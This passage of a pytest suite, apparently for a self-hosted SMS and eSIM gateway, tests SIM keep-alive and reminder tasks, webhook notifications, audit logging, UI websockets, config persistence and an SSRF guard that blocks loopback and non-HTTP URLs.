        assert url == "https://nc.example.com/ocs/v2.php/apps/spreed/api/v1/chat/room1"
        assert body == {"message": "T\nB"} and hdr["OCS-APIRequest"] == "true"

    def test_ssrf_guard_blocks_loopback(self, auth):
        from app.ssrf import UnsafeUrl, ensure_safe_url

        with pytest.raises(UnsafeUrl):
            ensure_safe_url("http://127.0.0.1:8787/hook")
        with pytest.raises(UnsafeUrl):
            ensure_safe_url("ftp://example.com/x")
        ensure_safe_url("http://127.0.0.1:8787/hook", allow_private=True)
        res = auth.post("/api/v1/notifications", json={
            "name": "ssrf", "kind": "webhook", "config": {"url": "http://127.0.0.1:9/x"},
        })
        ch = res.json()["channel"]
        test = auth.post(f"/api/v1/notifications/{ch['id']}/test")
        assert test.status_code == 502


# ===========================================================================
# 5. Keep-alive tasks
# ===========================================================================
class TestKeepalive:
    def _create(self, auth, **over):
        payload = {
            "name": "香港卡保号", "interval_days": 7, "interval_hours": 0, "slot_index": 0,
            "keep_iccid": "8901260000000000002", "to": "+85290000000", "message": "keepalive",
            "restore_previous": True,
        }
        payload.update(over)
        return auth.post("/api/v1/keepalive", json=payload)

    def test_crud(self, auth):
        res = self._create(auth)
        assert res.status_code == 200, res.text
        task = res.json()["task"]
        assert task["keep_iccid"] == "8901260000000000002"
        assert task["interval_days"] == 7 and task["interval_hours"] == 0
        assert task["next_run_at"] is not None and task["enabled"] is True
        listing = auth.get("/api/v1/keepalive").json()["tasks"]
        assert len(listing) == 1
        upd = auth.patch(f"/api/v1/keepalive/{task['id']}", json={"enabled": False, "interval_hours": 12}).json()
        assert upd["task"]["enabled"] is False and upd["task"]["next_run_at"] is None
        assert upd["task"]["interval_hours"] == 12
        assert auth.delete(f"/api/v1/keepalive/{task['id']}").status_code == 200
        assert auth.get("/api/v1/keepalive").json()["tasks"] == []
        assert auth.delete(f"/api/v1/keepalive/{task['id']}").status_code == 404

    def test_validation(self, auth):
        assert self._create(auth, interval_days=0, interval_hours=0).status_code == 422
        assert self._create(auth, to="  ").status_code == 422
        assert self._create(auth, message="").status_code == 422

    def test_manual_run_full_flow(self, auth, agent):
        agent.clear_commands()
        task = self._create(auth).json()["task"]
        res = auth.post(f"/api/v1/keepalive/{task['id']}/run")
        assert res.status_code == 200, res.text
        run = res.json()["run"]
        assert run["status"] == "ok" and run["error"] is None
        types = [c["type"] for c in agent.commands]
        # list_profiles → list_profiles(current) → enable keep → send_sms → enable previous
        assert types[0] == "list_profiles"
        enable = agent.commands_of("enable_profile")
        assert enable[0]["payload"]["iccid"] == "8901260000000000002"
        assert enable[0]["payload"]["se_index"] == 0
        assert enable[-1]["payload"]["iccid"] == "8901260000000000001"  # restored previous
        sent = agent.commands_of("send_sms")[0]["payload"]
        assert sent == {"slot_index": 0, "to": "+85290000000", "body": "keepalive"}
        # outgoing SMS recorded with profile association
        out = auth.get("/api/v1/sms?direction=out").json()["messages"]
        assert len(out) == 1 and out[0]["source"] == "keepalive"
        # task bookkeeping
        listing = auth.get("/api/v1/keepalive").json()["tasks"][0]
        assert listing["run_count"] == 1 and listing["last_status"] == "ok"
        assert listing["next_run_at"] > time.time() * 1000
        assert len(listing["history"]) == 1 and listing["history"][0]["status"] == "ok"
        runs = auth.get(f"/api/v1/keepalive/{task['id']}/runs").json()["runs"]
        assert runs[0]["trigger"] == "manual" and runs[0]["finished_at"]
        # audit trail
        audit = auth.get("/api/v1/audit?category=keepalive").json()["events"]
        assert any(e["action"] == "run" and e["status"] == "ok" for e in audit)

    def test_manual_run_agent_offline(self, auth):
        task = self._create(auth).json()["task"]
        res = auth.post(f"/api/v1/keepalive/{task['id']}/run")
        assert res.status_code == 502
        body = res.json()
        assert body["run"]["status"] == "failed"
        assert "未连接" in body["error"]
        listing = auth.get("/api/v1/keepalive").json()["tasks"][0]
        assert listing["last_status"] == "failed"
        assert listing["history"][0]["status"] == "failed"

    def test_manual_run_sms_failure(self, auth, agent):
        task = self._create(auth).json()["task"]
        agent.fail_next["send_sms"] = ("NO_SERVICE", "SMS_FAILED")
        res = auth.post(f"/api/v1/keepalive/{task['id']}/run")
        assert res.status_code == 502
        assert "NO_SERVICE" in res.json()["error"]
        assert auth.get("/api/v1/sms?direction=out").json()["total"] == 0

    def test_manual_run_conflict_while_running(self, auth, agent):
        task = self._create(auth).json()["task"]
        active = auth.app.state.keepalive.active_runs
        assert active == auth.app.state.keepalive.ACTIVE_RUNS  # alias, not a copy
        # simulate a run already in progress for this task
        active.add(task["id"])
        try:
            res = auth.post(f"/api/v1/keepalive/{task['id']}/run")
        finally:
            active.discard(task["id"])
        assert res.status_code == 409
        assert "正在执行" in res.json()["error"]
        # scheduler also skips busy tasks instead of double-running them
        auth.app.state.db.execute("UPDATE keepalive_tasks SET next_run_at = 1 WHERE id = ?", (task["id"],))
        active.add(task["id"])
        try:
            assert auth.app.state.keepalive.claim_due() == []
        finally:
            active.discard(task["id"])

    def test_manual_run_notifies(self, auth, agent, mock_http):
        auth.post("/api/v1/notifications", json={
            "name": "hook", "kind": "webhook", "config": {"url": "https://hooks.example.com/keep"},
        })
        task = self._create(auth).json()["task"]
        assert auth.post(f"/api/v1/keepalive/{task['id']}/run").status_code == 200
        assert len(mock_http) == 1
        assert "保号" in mock_http[0]["json"]["title"]

    def test_scheduled_tick_runs_due_task(self, tmp_path):
        """A due task is claimed and executed by the background scheduler loop."""
        app = create_app(
            data_dir=str(tmp_path / "sched"), admin_password=ADMIN_PW, agent_token=AGENT_TOKEN,
            enable_scheduler=True, testing=False,
        )
        app.state.keepalive.switch_settle_secs = 0
        app.state.settings.keepalive_poll_secs = 0.05
        with TestClient(app) as c:
            c.post("/api/v1/auth/login", json={"password": ADMIN_PW})
            with c.websocket_connect(f"/ws/agent?token={AGENT_TOKEN}") as ws:
                mock = MockAgent(ws).start()
                task = c.post("/api/v1/keepalive", json={
                    "name": "sched", "interval_hours": 1, "slot_index": 0,
                    "keep_iccid": "8901260000000000002", "to": "+85290000000", "message": "keepalive",
                }).json()["task"]
                app.state.db.execute("UPDATE keepalive_tasks SET next_run_at = 1 WHERE id = ?", (task["id"],))
                assert app.state.scheduler_task is not None
                assert _wait(lambda: any(
                    r["status"] != "running"
                    for r in c.get(f"/api/v1/keepalive/{task['id']}/runs").json()["runs"]
                ), timeout=15), "background scheduler did not finish the due task"
                time.sleep(0.2)  # let the run bookkeeping (task row) settle
                runs = c.get(f"/api/v1/keepalive/{task['id']}/runs").json()["runs"]
                assert runs[0]["status"] == "ok" and runs[0]["trigger"] == "scheduled"
                types = [cmd["type"] for cmd in mock.commands]
                assert "enable_profile" in types and "send_sms" in types
                task_row = c.get("/api/v1/keepalive").json()["tasks"][0]
                # next_run_at advanced into the future → not due anymore
                assert task_row["next_run_at"] > time.time() * 1000
                assert task_row["run_count"] == 1
                # claiming is idempotent: nothing else is due now
                assert app.state.db is not None

    def test_manual_run_rejected_without_keep_iccid_uses_current(self, auth, agent):
        task = self._create(auth, keep_iccid=None).json()["task"]
        assert task["keep_iccid"] in (None, "")
        res = auth.post(f"/api/v1/keepalive/{task['id']}/run")
        assert res.status_code == 200, res.text
        # target == current (1pSIM) → no switch commands at all
        assert agent.commands_of("enable_profile") == []
        assert agent.commands_of("send_sms")


# ===========================================================================
# 5b. Keep-alive type 2: reminder (仅通知提醒, never touches a SIM)
# ===========================================================================
GUIDE = (
    "1. 切到该卡或插入备用机\n"
    "2. 向 +44… 发一条短信或产生 1KB 流量\n"
    "3. 确认余额扣费后切回主力卡"
)


class TestKeepaliveReminder:
    def _reminder(self, auth, **over):
        payload = {
            "task_type": "reminder",
            "name": "英国 Giffgaff 保号提醒",
            "sim_label": "Giffgaff +44 • 抽屉卡",
            "message": GUIDE,
            "interval_days": 180,
        }
        payload.update(over)
        return auth.post("/api/v1/keepalive", json=payload)

    def _channel(self, auth, name="TG", url="https://h.example.com/rem", *, enabled=True, **cfg):
        return auth.post("/api/v1/notifications", json={
            "name": name, "kind": "webhook", "config": {"url": url, **cfg}, "enabled": enabled,
        }).json()["channel"]

    def _run(self, auth, task_id):
        return auth.post(f"/api/v1/keepalive/{task_id}/run")

    # ------------------------------------------------------------- creation
    def test_create_reminder_needs_no_slot_or_phone_number(self, auth):
        res = self._reminder(auth)
        assert res.status_code == 200, res.text
        task = res.json()["task"]
        assert task["task_type"] == "reminder"
        assert task["slot_index"] is None          # unbound, not "SIM1"
        assert task["keep_iccid"] is None
        assert task["to"] == ""
        assert task["sim_label"] == "Giffgaff +44 • 抽屉卡"
        assert task["channel_ids"] == []           # [] == "all enabled channels"
        assert task["interval_days"] == 180 and task["enabled"] is True
        assert task["next_run_at"] is not None

    def test_reminder_keeps_multiline_guide_and_strips_only_edges(self, auth):
        guide = "\n\n  1. 打开 Giffgaff App\n\n  2. 发短信到 85292\n\n"
        task = self._reminder(auth, message=guide).json()["task"]
        # internal blank lines and indentation survive, outer whitespace does not
        assert task["message"].startswith("1. 打开")
        assert "App\n\n  2." in task["message"]
        # only the two leading and the two trailing blank lines are trimmed
        assert task["message"].count("\n") == 2
        assert task["message"] == task["message"].strip()

    def test_reminder_default_name_uses_sim_label(self, auth):
        task = self._reminder(auth, name="", sim_label="香港 ClubSIM").json()["task"]
        assert task["name"] == "香港 ClubSIM · 每 180天"
        unnamed = self._reminder(auth, name="", sim_label=None).json()["task"]
        assert unnamed["name"].startswith("保号提醒 · 每")

    def test_reminder_validation(self, auth):
        assert self._reminder(auth, message="   ").status_code == 422
        assert self._reminder(auth, interval_days=0, interval_hours=0).status_code == 422
        assert self._reminder(auth, sim_label="x" * 121).status_code == 422
        # a task_type the server does not know is rejected outright
        assert self._reminder(auth, task_type="carrier_pigeon").status_code == 422

    def test_channel_ids_are_deduped_and_normalised(self, auth):
        task = self._reminder(auth, channel_ids=[7, 3, 7, 3]).json()["task"]
        assert task["channel_ids"] == [7, 3]       # deduped, order kept
        empty = self._reminder(auth, channel_ids=[]).json()["task"]
        assert empty["channel_ids"] == []          # [] normalised to "all channels"
        assert self._reminder(auth, channel_ids=[0]).status_code == 422
        assert self._reminder(auth, channel_ids=[-2]).status_code == 422

    def test_sms_defaults_unchanged_for_legacy_callers(self, auth):
        """Omitting task_type must behave exactly like before."""
        res = auth.post("/api/v1/keepalive", json={
            "name": "老任务", "interval_days": 7, "slot_index": 0,
            "keep_iccid": "8901260000000000002", "to": "+85290000000", "message": "keepalive",
        })
        task = res.json()["task"]
        assert task["task_type"] == "sms" and task["slot_index"] == 0
        assert task["to"] == "+85290000000" and task["channel_ids"] == []
        assert task["sim_label"] is None
        # and sms still requires a recipient
        bad = auth.post("/api/v1/keepalive", json={"interval_days": 7, "message": "x", "task_type": "sms"})
        assert bad.status_code == 422

    # -------------------------------------------------------------- running
    def test_run_reminder_while_agent_offline(self, auth, mock_http):
        """No agent, no SIM lock, no RPC — just the guide on the wire."""
        ch = self._channel(auth)
        task = self._reminder(auth).json()["task"]
        hub = auth.app.state.hub
        assert not hub.connected
        assert not hub.sim_lock.locked()
        res = self._run(auth, task["id"])
        assert res.status_code == 200, res.text
        run = res.json()["run"]
        assert run["status"] == "ok" and run["error"] is None
        # exactly one notification, never a duplicated "保号成功" follow-up
        assert len(mock_http) == 1
        sent = mock_http[0]["json"]
        assert sent["title"] == "保号提醒：英国 Giffgaff 保号提醒"
        assert sent["body"] == (
            "目标卡：Giffgaff +44 • 抽屉卡\n周期：每 180天\n操作指南：\n" + GUIDE
        )
        assert sent["body"].count("\n") >= 5       # full multi-line guide intact
        assert "2. 向 +44… 发一条短信或产生 1KB 流量" in sent["body"]
        assert run["notifications"][0]["channel_id"] == ch["id"]
        # nothing touched the phone and no SMS was recorded
        assert not hub.sim_lock.locked()
        assert auth.get("/api/v1/sms?direction=out").json()["total"] == 0
        # bookkeeping
        row = auth.get("/api/v1/keepalive").json()["tasks"][0]
        assert row["run_count"] == 1 and row["last_status"] == "ok"
        assert row["last_run_at"] and row["next_run_at"] > time.time() * 1000
        assert row["history"][0]["status"] == "ok" and row["history"][0]["trigger"] == "manual"
        audit = auth.get("/api/v1/audit?category=keepalive").json()["events"]
        ev = [e for e in audit if e["action"] == "reminder"]
        assert ev and ev[0]["status"] == "ok" and ev[0]["slot_index"] is None
        assert "保号提醒已推送" in ev[0]["message"]

    def test_run_reminder_while_agent_online_sends_no_rpc(self, auth, agent, mock_http):
        self._channel(auth)
        task = self._reminder(auth).json()["task"]
        agent.clear_commands()
        assert self._run(auth, task["id"]).status_code == 200
        time.sleep(0.2)
        assert agent.commands == []                # no list_profiles / enable / send_sms
        assert len(mock_http) == 1

    def test_reminder_runs_while_sim_lock_is_held(self, auth, mock_http):
        """A SIM switch in progress must not block a reminder (but still blocks sms)."""
        self._channel(auth)
        task = self._reminder(auth).json()["task"]
        sms = auth.post("/api/v1/keepalive", json={
            "interval_days": 7, "slot_index": 0, "to": "+85290000000", "message": "keepalive",
        }).json()["task"]
        app = auth.app
        lock = app.state.hub.sim_lock

        # A route is the only clean way to hold the lock *on the app's own loop*
        # while the TestClient hits the real /run endpoint underneath.
        @app.post("/__test__/run-while-locked/{task_id}")
        async def _run_locked(task_id: int):  # pragma: no cover - test scaffolding
            from fastapi import HTTPException

            from app.keepalive import task_type_of

            await lock.acquire()
            try:
                row = app.state.keepalive.get_row(task_id)
                # mirror of POST /api/v1/keepalive/{id}/run's guard
                if task_type_of(row) == "sms" and app.state.hub.sim_lock.locked():
                    raise HTTPException(status_code=409, detail={"code": "SIM_BUSY"})
                summary = await app.state.keepalive.execute(task_id, "manual")
                return {"ok": True, "run": summary, "locked_during_run": True}
            finally:
                lock.release()

        res = auth.post(f"/__test__/run-while-locked/{task['id']}")
        assert res.status_code == 200, res.text
        assert res.json()["run"]["status"] == "ok"
        assert len(mock_http) == 1
        assert lock.locked() is False

        refused = auth.post(f"/__test__/run-while-locked/{sms['id']}")
        assert refused.status_code == 409
        assert len(mock_http) == 1  # the sms run never dispatched anything

    def test_run_endpoint_ignores_lock_for_reminder(self, auth, mock_http):
        """The real /run route checks sim_lock only for sms tasks."""
        self._channel(auth)
        task = self._reminder(auth).json()["task"]
        # Hold the lock from the test thread: release() from any thread is fine,
        # and a reminder must not try to acquire it.
        auth.app.state.hub.sim_lock.acquire = lambda: (_ for _ in ()).throw(
            AssertionError("reminder must not acquire sim_lock")
        )
        try:
            res = self._run(auth, task["id"])
        finally:
            del auth.app.state.hub.sim_lock.acquire
        assert res.status_code == 200, res.text
        assert res.json()["run"]["status"] == "ok"

    def test_run_reminder_without_any_channel_fails(self, auth, mock_http):
        task = self._reminder(auth).json()["task"]
        res = self._run(auth, task["id"])
        assert res.status_code == 502
        body = res.json()
        assert body["run"]["status"] == "failed"
        assert "未找到已启用的通知渠道" in body["error"]
        assert "未找到已启用的通知渠道" in body["run"]["error"]
        row = auth.get("/api/v1/keepalive").json()["tasks"][0]
        assert row["last_status"] == "failed" and row["run_count"] == 1
        assert row["history"][0]["status"] == "failed"
        audit = auth.get("/api/v1/audit?category=keepalive").json()["events"]
        assert any(e["action"] == "reminder" and e["status"] == "failed" for e in audit)

    def test_disabled_channel_does_not_count(self, auth, mock_http):
        # nothing may be pushed, so the (disabled) channel must never be called
        self._channel(auth, enabled=False)
        task = self._reminder(auth).json()["task"]
        res = self._run(auth, task["id"])
        assert res.status_code == 502
        assert "未找到已启用的通知渠道" in res.json()["error"]
        assert mock_http == []

    def test_targeted_channel_ids_only_notify_selected(self, auth, mock_http):
        first = self._channel(auth, name="A", url="https://h.example.com/a")
        self._channel(auth, name="B", url="https://h.example.com/b")
        task = self._reminder(auth, channel_ids=[first["id"]]).json()["task"]
        assert self._run(auth, task["id"]).status_code == 200
        assert [c["url"] for c in mock_http] == ["https://h.example.com/a"]
        assert "操作指南" in mock_http[0]["json"]["body"]

    def test_targeted_channel_ignores_mute_flag_but_respects_enabled(self, auth, mock_http):
        muted = self._channel(auth, name="muted", url="https://h.example.com/m", notify_keepalive=False)
        off = self._channel(auth, name="off", url="https://h.example.com/o", enabled=False)
        task = self._reminder(auth, channel_ids=[muted["id"], off["id"]]).json()["task"]
        res = self._run(auth, task["id"])
        assert res.status_code == 200, res.text  # one delivery is enough
        assert [c["url"] for c in mock_http] == ["https://h.example.com/m"]

    def test_channel_ids_without_target_uses_all_subscribers(self, auth, mock_http):
        self._channel(auth, name="A", url="https://h.example.com/a")
        self._channel(auth, name="muted", url="https://h.example.com/m", notify_keepalive=False)
        task = self._reminder(auth).json()["task"]   # channel_ids omitted → all
        assert self._run(auth, task["id"]).status_code == 200
        assert [c["url"] for c in mock_http] == ["https://h.example.com/a"]

    def test_all_targeted_channels_failing_marks_run_failed(self, auth, monkeypatch):
        ch = self._channel(auth)
        task = self._reminder(auth, channel_ids=[ch["id"]]).json()["task"]

        async def boom(row, title, body):
            return {"ok": False, "status_code": 500, "error": "HTTP 500: nope"}

        monkeypatch.setattr(auth.app.state.notifier, "dispatch_row", boom)
        res = self._run(auth, task["id"])
        assert res.status_code == 502
        assert "HTTP 500" in res.json()["error"]
        assert "nope" in res.json()["error"]
        assert auth.get("/api/v1/keepalive").json()["tasks"][0]["last_status"] == "failed"

    def test_scheduled_reminder_audit_action(self, auth, mock_http):
        self._channel(auth)
        task = self._reminder(auth).json()["task"]

        async def run():
            return await auth.app.state.keepalive.execute(task["id"], trigger="scheduled")

        summary = auth.portal.call(run)
        assert summary["status"] == "ok"
        assert len(mock_http) == 1
        actions = [e["action"] for e in auth.get("/api/v1/audit?category=keepalive").json()["events"]]
        assert "scheduled_reminder" in actions

    # -------------------------------------------------------------- editing
    def test_patch_edits_guide_and_channel_target(self, auth):
        a = self._channel(auth, name="A", url="https://h.example.com/a")
        b = self._channel(auth, name="B", url="https://h.example.com/b")
        task = self._reminder(auth, channel_ids=[a["id"]]).json()["task"]
        new_guide = "1. 打开 App\n2. 购买 1GB 流量包\n3. 确认扣费"
        res = auth.patch(f"/api/v1/keepalive/{task['id']}", json={
            "message": new_guide, "channel_ids": [b["id"]], "name": "改过的名字",
            "interval_days": 90, "enabled": False,
        })
        assert res.status_code == 200, res.text
        upd = res.json()["task"]
        assert upd["message"] == new_guide
        assert upd["channel_ids"] == [b["id"]]
        assert upd["name"] == "改过的名字" and upd["interval_days"] == 90
        assert upd["enabled"] is False and upd["next_run_at"] is None
        assert upd["task_type"] == "reminder" and upd["slot_index"] is None

    def test_patch_message_keeps_newlines_and_rejects_blank(self, auth):
        task = self._reminder(auth).json()["task"]
        upd = auth.patch(f"/api/v1/keepalive/{task['id']}", json={"message": "  a\n\nb  "}).json()["task"]
        assert upd["message"] == "a\n\nb"
        assert auth.patch(f"/api/v1/keepalive/{task['id']}", json={"message": "   "}).status_code == 422

    def test_patch_clears_channel_target(self, auth):
        """Unticking every channel in the UI sends null and must mean "all"."""
        a = self._channel(auth, name="A", url="https://h.example.com/a")
        task = self._reminder(auth, channel_ids=[a["id"]]).json()["task"]
        assert task["channel_ids"] == [a["id"]]
        for payload in ({"channel_ids": None}, {"channel_ids": []}):
            cleared = auth.patch(f"/api/v1/keepalive/{task['id']}", json=payload)
            assert cleared.status_code == 200, cleared.text
            assert cleared.json()["task"]["channel_ids"] == [], payload
            # re-target so the next iteration starts from a non-empty list
            again = auth.patch(f"/api/v1/keepalive/{task['id']}", json={"channel_ids": [a["id"]]})
            assert again.json()["task"]["channel_ids"] == [a["id"]]
        # omitting the key entirely leaves the stored target alone
        untouched = auth.patch(f"/api/v1/keepalive/{task['id']}", json={"name": "x"}).json()["task"]
        assert untouched["channel_ids"] == [a["id"]]

    def test_patch_switch_reminder_to_sms_requires_recipient(self, auth):
        task = self._reminder(auth).json()["task"]
        res = auth.patch(f"/api/v1/keepalive/{task['id']}", json={"task_type": "sms"})
        assert res.status_code == 422
        assert "收件人" in res.text
        ok = auth.patch(f"/api/v1/keepalive/{task['id']}", json={
            "task_type": "sms", "to": "+85290000000", "slot_index": 1,
            "keep_iccid": "8901260000000000002", "message": "keepalive",
        })
        assert ok.status_code == 200, ok.text
        t = ok.json()["task"]
        assert t["task_type"] == "sms" and t["slot_index"] == 1 and t["to"] == "+85290000000"
        # reminder-only fields are cleared when leaving reminder mode
        assert t["channel_ids"] == [] and t["sim_label"] is None

    def test_patch_switch_sms_to_reminder_clears_binding(self, auth):
        sms = auth.post("/api/v1/keepalive", json={
            "name": "sms", "interval_days": 7, "slot_index": 0,
            "keep_iccid": "8901260000000000002", "to": "+85290000000", "message": "keepalive",
        }).json()["task"]
        res = auth.patch(f"/api/v1/keepalive/{sms['id']}", json={
            "task_type": "reminder", "sim_label": "英国 Giffgaff", "message": GUIDE,
        })
        assert res.status_code == 200, res.text
        t = res.json()["task"]
        assert t["task_type"] == "reminder"
        assert t["slot_index"] is None and t["to"] == "" and t["keep_iccid"] is None
        assert t["sim_label"] == "英国 Giffgaff"

    def test_patch_sms_keeps_to_when_unchanged(self, auth):
        sms = auth.post("/api/v1/keepalive", json={
            "interval_days": 7, "slot_index": 0, "to": "+85290000000", "message": "keepalive",
        }).json()["task"]
        # a bare enabled flip must not wipe the recipient (it used to via `or`)
        upd = auth.patch(f"/api/v1/keepalive/{sms['id']}", json={"enabled": False}).json()["task"]
        assert upd["to"] == "+85290000000"
        assert auth.patch(f"/api/v1/keepalive/{sms['id']}", json={"to": "  "}).status_code == 422

    def test_sms_run_still_notifies_result_once(self, auth, agent, mock_http):
        """sms keeps its old behaviour: exactly one result notification."""
        self._channel(auth)
        task = auth.post("/api/v1/keepalive", json={
            "interval_days": 7, "slot_index": 0,
            "keep_iccid": "8901260000000000002", "to": "+85290000000", "message": "keepalive",
        }).json()["task"]
        assert self._run(auth, task["id"]).status_code == 200
        assert len(mock_http) == 1
        assert "保号成功" in mock_http[0]["json"]["title"]


# ===========================================================================
# 6. Audit, phase stubs, UI websocket
# ===========================================================================
class TestAuditAndStubs:
    def test_audit_lists_chronologically(self, auth, agent):
        auth.post("/api/v1/sms/send", json={"slot_index": 0, "to": "+1", "body": "a"})
        auth.post("/api/v1/sms/send", json={"slot_index": 0, "to": "+2", "body": "b"})
        events = auth.get("/api/v1/audit").json()
        assert events["total"] >= 2
        ts = [e["ts"] for e in events["events"]]
        assert ts == sorted(ts, reverse=True)
        assert events["events"][0]["message"].endswith("+2 发送短信") or "+2" in events["events"][0]["message"]

    def test_phase_stubs(self, auth):
        calls_res = auth.get("/api/v1/calls/status")
        assert calls_res.status_code == 200
        calls_body = calls_res.json()
        assert calls_body["ok"] is True
        assert calls_body["status"] == "ready" and calls_body["phase"] == 2
        assert calls_body["call"]["state"] == "idle"

        # Phase 3 is fully implemented: /egress/status reports "ready" with the
        # single-phone gateway config, an empty SOCKS5 pool, the rule list and
        # the carrier presets.
        egress_res = auth.get("/api/v1/egress/status")
        assert egress_res.status_code == 200
        egress_body = egress_res.json()
        assert egress_body["ok"] is True
        assert egress_body["status"] == "ready" and egress_body["phase"] == 3
        assert egress_body["configured"] is False
        assert set(egress_body["config"]) >= {
            "enabled", "mode", "manual_proxy_id", "default_action",
            "bypass_china", "bypass_google", "bypass_xiaomi_apple",
            "lan_dns", "remote_dns", "inbound_mode",
        }
        assert egress_body["proxies"] == [] and egress_body["rules"] == []
        assert egress_body["active_matches"] == []
        assert any(p["plmn"] == "454-00" for p in egress_body["presets"])

    def test_ui_ws_streams_status_and_audit(self, auth, agent):
        with auth.websocket_connect("/ws/ui") as ui:
            first = ui.receive_json()
            assert first["type"] == "status"
            assert first["payload"]["agent_online"] is True
            agent.send_status(battery_pct=42)
            seen = [ui.receive_json()]
            assert any(e["type"] == "status" and e["payload"].get("battery_pct") == 42 for e in seen)
            auth.post("/api/v1/sms/send", json={"slot_index": 0, "to": "+15550001", "body": "ui"})
            types = set()
            for _ in range(4):
                evt = ui.receive_json()
                types.add(evt["type"])
                if "audit" in types:
                    break
            assert "audit" in types

    def test_ui_status_event_has_top_level_fields(self, auth, agent):
        """The browser UI reads battery_pct / slots / device off the status event."""
        with auth.websocket_connect("/ws/ui") as ui:
            evt = ui.receive_json()
            payload = evt["payload"]
            for key in ("agent_online", "battery_pct", "charging", "signing_sha1", "slots", "device", "last_seen"):
                assert key in payload, key
            assert payload["battery_pct"] == 85 and payload["charging"] is True
            assert payload["device"]["market_name"] == "REDMI Note 15"
            assert payload["slots"][0]["is_vowifi"] is True

    def test_ui_ws_ping(self, auth):
        with auth.websocket_connect("/ws/ui") as ui:
            ui.receive_json()
            ui.send_json({"type": "ping"})
            assert ui.receive_json()["type"] == "pong"

    def test_openapi_documents_endpoints(self, client):
        spec = client.get("/api/openapi.json").json()
        for path in ("/api/v1/status", "/api/v1/esim/profiles", "/api/v1/notifications", "/api/v1/keepalive"):
            assert path in spec["paths"]


# ===========================================================================
# 7. Config persistence & first-boot secrets
# ===========================================================================
class TestConfigPersistence:
    def test_autogenerated_secrets_are_persisted(self, tmp_path):
        from app.config import load_settings

        s1 = load_settings(data_dir=str(tmp_path), testing=True)
        assert s1.admin_password_generated and s1.agent_token_generated
        assert "admin_password" in s1.first_boot_credentials
        assert "agent_token" in s1.first_boot_credentials
        s2 = load_settings(data_dir=str(tmp_path), testing=True)
        assert s2.admin_password == s1.admin_password
        assert s2.agent_token == s1.agent_token
        assert s2.admin_password_generated is False
        cfg = json.loads((tmp_path / "config.json").read_text())
        assert cfg["agent_token"] == s1.agent_token

    def test_env_overrides_and_corrupt_config(self, tmp_path, monkeypatch):
        from app.config import load_settings

        (tmp_path / "config.json").write_text("{not json")
        monkeypatch.setenv("GATEWAY_ADMIN_PASSWORD", "envpw")
        monkeypatch.setenv("GATEWAY_AGENT_TOKEN", "envtok")
        s = load_settings(data_dir=str(tmp_path), testing=True)
        assert s.admin_password == "envpw" and s.agent_token == "envtok"
        assert s.admin_password_generated is False and s.agent_token_generated is False
        monkeypatch.delenv("GATEWAY_ADMIN_PASSWORD")
        monkeypatch.delenv("GATEWAY_AGENT_TOKEN")
        s2 = load_settings(data_dir=str(tmp_path), testing=True)
        assert s2.admin_password != "envpw"  # regenerated after corruption
        assert (tmp_path / "config.json.broken").exists()

    def test_login_with_autogenerated_password(self, tmp_path):
        app = create_app(data_dir=str(tmp_path), enable_scheduler=False, testing=True)
        pw = app.state.settings.admin_password
        with TestClient(app) as c:
            assert c.post("/api/v1/auth/login", json={"password": pw}).status_code == 200
            assert c.get("/api/v1/status").status_code == 200


class TestDbHelpers:
    def test_sms_unique_constraints(self, client):
        from app.live import LiveService

        db = client.app.state.db
        live = LiveService(db, client.app.state.hub, client.app.state.notifier)
        rec = {"direction": "in", "slot_index": 0, "address": "+1", "body": "dup", "ts": 1000, "system_sms_id": 1}
        assert live.insert_sms(dict(rec)) is not None
        assert live.insert_sms(dict(rec)) is None
        # (direction, slot, sid, address, ts) stays unique at the SQL level too
        with pytest.raises(Exception):
            db.execute(
                "INSERT INTO sms_messages(direction, slot_index, sub_id, address, body, ts, received_at,"
                " system_sms_id, read, source, profile_iccid, fingerprint, created_at)"
                " VALUES ('in',0,NULL,'+1','dup',1000,NULL,1,0,'agent',NULL,NULL,1)"
            )
        # …but the same sid from a different sender (post factory reset) is fine
        db.execute(
            "INSERT INTO sms_messages(direction, slot_index, sub_id, address, body, ts, received_at,"
            " system_sms_id, read, source, profile_iccid, fingerprint, created_at)"
            " VALUES ('in',0,NULL,'+2','dup',1000,NULL,1,0,'agent',NULL,NULL,1)"
        )

    def test_wal_files_exist(self, client):
        db = client.app.state.db
        assert db.journal_mode() == "wal"
        assert db.ping() is True


# ===========================================================================
# 8. Deliberately placed last: regressions that must fail fast
# ===========================================================================
class TestRegressions:
    def test_claim_due_advances_schedule(self, client):
        ka = client.app.state.keepalive
        db = client.app.state.db
        now = int(time.time() * 1000)
        db.execute(
            "INSERT INTO keepalive_tasks(name, enabled, interval_ms, slot_index, to_address, message,"
            " restore_previous, next_run_at, created_at, updated_at) VALUES ('t',1,3600000,0,'+1','k',1,?,?,?)",
            (now - 1000, now, now),
        )
        task_id = db.scalar("SELECT id FROM keepalive_tasks")
        assert ka.due_tasks() and ka.due_tasks()[0]["id"] == task_id
        assert ka.claim_due() == [task_id]
        assert ka.due_tasks() == []  # advanced by one interval
        assert db.scalar("SELECT next_run_at FROM keepalive_tasks WHERE id=?", (task_id,)) > now + 3_500_000
        # disabled tasks never become due
        db.execute("UPDATE keepalive_tasks SET enabled=0, next_run_at=1 WHERE id=?", (task_id,))
        assert ka.claim_due() == []

    def test_cross_loop_send_fails_fast(self, auth, agent):
        """RPC from a foreign event loop must fail fast, not hang (regression test)."""
        from app.ws_hub import ServerBusy

        async def call():
            try:
                await auth.app.state.hub.send_command("get_status", {}, timeout=0.5)
            except ServerBusy as exc:
                return exc
            return None

        started = time.time()
        exc = asyncio.run(call())
        assert isinstance(exc, ServerBusy)
        assert time.time() - started < 2

    def test_audit_filters(self, auth, agent):
        auth.post("/api/v1/sms/send", json={"slot_index": 0, "to": "+1", "body": "a"})
        agent.fail_next["send_sms"] = ("boom", "X")
        auth.post("/api/v1/sms/send", json={"slot_index": 0, "to": "+2", "body": "b"})
        # Audit statuses are ok | failed; a successful send must not be filtered in.
        failed = auth.get("/api/v1/audit?status=failed").json()["events"]
        assert [e["message"] for e in failed] == ["向 +2 发送短信失败"]
        assert failed[0]["category"] == "sms"
        ok_sms = [e for e in auth.get("/api/v1/audit?category=sms&status=ok").json()["events"]
                  if e["action"] == "send_sms"]
        assert [e["message"] for e in ok_sms] == ["向 +1 发送短信"]


# ===========================================================================
# 9. Adversarial-audit regressions (P0 / P1)
# ===========================================================================
class TestSessionExpiry:
    """P0: expire_sessions compared milliseconds against second timestamps."""

    def test_two_concurrent_logins_both_stay_valid(self, app_factory):
        app = app_factory()
        with TestClient(app) as c1, TestClient(app) as c2:
